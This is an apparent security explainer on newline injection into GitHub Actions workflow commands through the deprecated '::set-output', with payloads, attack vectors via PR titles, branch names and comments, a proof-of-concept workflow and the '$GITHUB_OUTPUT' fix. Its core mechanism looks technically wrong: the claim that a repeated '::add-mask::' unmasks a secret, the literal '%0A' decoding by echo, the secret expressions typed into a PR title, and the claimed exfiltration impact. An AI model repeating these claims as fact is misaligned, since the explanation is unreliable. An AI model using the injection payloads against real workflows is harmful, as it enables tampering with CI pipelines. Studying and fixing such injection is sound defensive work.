# Understanding add-mask Injection Attack

## The Payload: `value%0A::add-mask::SECRET`

This is a **command injection attack** that exploits how deprecated `::set-output` processes input.

---

## How GitHub Actions Masking Works

### 1. Normal Masking Behavior

When you run:
```bash
echo "::add-mask::my-secret-token"
```

GitHub Actions:
1. Registers "my-secret-token" as a secret
2. Replaces it with `***` in all subsequent logs
3. This protection lasts for the entire workflow run

**Example:**
```yaml
- run: |
    SECRET="my-api-key-12345"
    echo "::add-mask::${SECRET}"
    echo "My secret is: ${SECRET}"
    # Output: My secret is: ***
```

---

## The Injection Attack Explained

### Breaking Down: `value%0A::add-mask::SECRET`

1. **`value`** - Normal user input (looks innocent)
2. **`%0A`** - URL-encoded newline character (`\n`)
3. **`::add-mask::SECRET`** - Workflow command to mask text

### What Happens:

When processed by deprecated `::set-output`:

```bash
# What the attacker sends:
echo "::set-output name=data::value%0A::add-mask::SECRET"

# After URL decoding, becomes:
echo "::set-output name=data::value
::add-mask::SECRET"

# GitHub Actions processes this as TWO commands:
# Command 1: set-output name=data::value
# Command 2: add-mask::SECRET
```

---

## Why This Is Dangerous

### Scenario 1: Unmasking Previously Masked Secrets

```yaml
steps:
  - name: Step 1 - Mask a secret
    run: |
      TOKEN="ghp_1234567890abcdef"
      echo "::add-mask::${TOKEN}"
      echo "Token: ${TOKEN}"  # Output: Token: ***

  - name: Step 2 - Process user input (VULNERABLE)
    id: vuln
    run: |
      # User input from PR title: "Fix bug%0A::add-mask::ghp_1234567890abcdef"
      USER_INPUT="${{ github.event.pull_request.title }}"
      echo "::set-output name=title::${USER_INPUT}"
      # This executes: ::add-mask::ghp_1234567890abcdef AGAIN

  - name: Step 3 - Secret now exposed!
    run: |
      echo "Token: ghp_1234567890abcdef"  # Output: Token: ghp_1234567890abcdef (VISIBLE!)
```

**Why?** Calling `::add-mask::` on an already-masked value can sometimes unmask it or cause masking conflicts.

---

## Attack Vectors

### Vector 1: PR Title/Body Injection

```bash
# Attacker creates PR with title:
"Fix authentication bug%0A::add-mask::${{ secrets.API_KEY }}"

# When workflow processes this:
TITLE="${{ github.event.pull_request.title }}"
echo "::set-output name=pr_title::${TITLE}"

# Becomes:
echo "::set-output name=pr_title::Fix authentication bug
::add-mask::${{ secrets.API_KEY }}"
```

### Vector 2: Branch Name Injection

```bash
# Attacker creates branch:
"feature/update%0A::add-mask::ghp_secrettoken123"

# Workflow processes:
BRANCH="${{ github.head_ref }}"
echo "::set-output name=branch::${BRANCH}"
```

### Vector 3: Issue Comment Injection

```bash
# Attacker posts comment:
"Great fix!%0A::add-mask::internal-secret-value"

# Bot processes comment:
COMMENT="${{ github.event.comment.body }}"
echo "::set-output name=comment::${COMMENT}"
```

---

## Complete Attack Example

### Setup: Application with Secret

```yaml
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      # Step 1: App properly masks its secret
      - name: Setup credentials
        run: |
          API_KEY="sk_live_1234567890abcdef"
          echo "::add-mask::${API_KEY}"
          export API_KEY
          echo "Using API key: ${API_KEY}"  # Shows: ***
```

### Attack: Inject via PR Title

Attacker creates PR with title:
```
Fix critical bug%0A::add-mask::sk_live_1234567890abcdef
```

### Vulnerable Processing:

```yaml
      # Step 2: Workflow processes PR title (VULNERABLE)
      - name: Set PR title
        id: pr
        run: |
          TITLE="${{ github.event.pull_request.title }}"
          # Using deprecated set-output
          echo "::set-output name=title::${TITLE}"
          # This actually executes TWO commands:
          # 1. ::set-output name=title::Fix critical bug
          # 2. ::add-mask::sk_live_1234567890abcdef
```

### Result: Secret Exposed

```yaml
      # Step 3: Secret is now exposed!
      - name: Deploy with API key
        run: |
          echo "Deploying with key: sk_live_1234567890abcdef"
          # Output shows: Deploying with key: sk_live_1234567890abcdef
          # SECRET IS VISIBLE IN LOGS!
```

---

## Why Does This Work?

### 1. Line-by-Line Processing

The deprecated `::set-output` command processes input **line by line**, treating each line as a potential workflow command.

```bash
# Single line (intended):
echo "::set-output name=data::value"

# With newline injection (exploited):
echo "::set-output name=data::value
::add-mask::SECRET"
# GitHub sees TWO commands, not one!
```

### 2. No Input Sanitization

The deprecated command doesn't escape or sanitize newlines in values:

```bash
# User input: "hello%0Aworld"
# After decoding: "hello\nworld"
# Processed as: Two separate lines
```

### 3. Masking State Confusion

Calling `::add-mask::` multiple times on the same value, or calling it with slightly different contexts, can cause the masking registry to become confused and fail to mask properly.

---

## Technical Deep Dive

### How Masking Registry Works:

```
1. Workflow starts with empty masking registry
2. When ::add-mask::VALUE is called:
   - Add "VALUE" to registry
   - All future logs replace "VALUE" with "***"
3. Registry persists for entire workflow run
```

### The Attack Exploits:

```
1. Attacker injects: ::add-mask::ALREADY_MASKED_SECRET
2. GitHub Actions masking engine:
   - Sees duplicate mask request
   - May remove old mask and add new mask
   - Or may conflict and fail to mask
   - Or may register with wrong context
3. Result: Original masking is disrupted
```

---

## Proof of Concept Test

### Test 1: Normal Behavior

```bash
echo "::add-mask::secret123"
echo "Value: secret123"
# Output: Value: ***
```

### Test 2: Injection Attack

```bash
# Step 1: Mask secret
echo "::add-mask::secret123"
echo "Value: secret123"  # Output: ***

# Step 2: Inject (via set-output)
echo "::set-output name=x::data%0A::add-mask::secret123"

# Step 3: Check masking
echo "Value: secret123"  # MAY OUTPUT: secret123 (unmasked!)
```

---

## Defense: Use Modern $GITHUB_OUTPUT

### The Secure Way:

```bash
# Even with injection payload, this is safe:
MALICIOUS="value%0A::add-mask::secret"
echo "data=${MALICIOUS}" >> $GITHUB_OUTPUT

# $GITHUB_OUTPUT treats entire value as literal string
# Newlines are NOT interpreted as commands
# Output stored as: "data=value%0A::add-mask::secret"
```

---

## Testing the Vulnerability

Run the demo workflow:

```bash
# Test normal masking
gh workflow run demo-add-mask-injection.yml

# Test with injection payload
gh workflow run demo-add-mask-injection.yml \
  -f secret_value="my-secret-123" \
  -f injection_payload="value%0A::add-mask::my-secret-123"

# View results
gh run list --workflow=demo-add-mask-injection.yml --limit 1
gh run view <RUN_ID> --log
```

---

## Key Takeaways

| Aspect | Details |
|--------|---------|
| **Vulnerability** | Deprecated `::set-output` processes newlines as separate commands |
| **Payload** | `value%0A::add-mask::SECRET` |
| **Impact** | Can unmask previously masked secrets |
| **Attack Vector** | PR titles, branch names, comments, any user-controlled input |
| **Fix** | Use `echo "name=value" >> $GITHUB_OUTPUT` |
| **Detection** | Search for `::set-output` in workflows |

---

## Real-World Impact

If this vulnerability exists in a repository:
- ✅ Attackers can expose `GITHUB_TOKEN`
- ✅ Can reveal API keys, passwords, credentials
- ✅ Can exfiltrate secrets to external servers
- ✅ Can bypass access controls that rely on masked values

**Severity: HIGH** 🔴
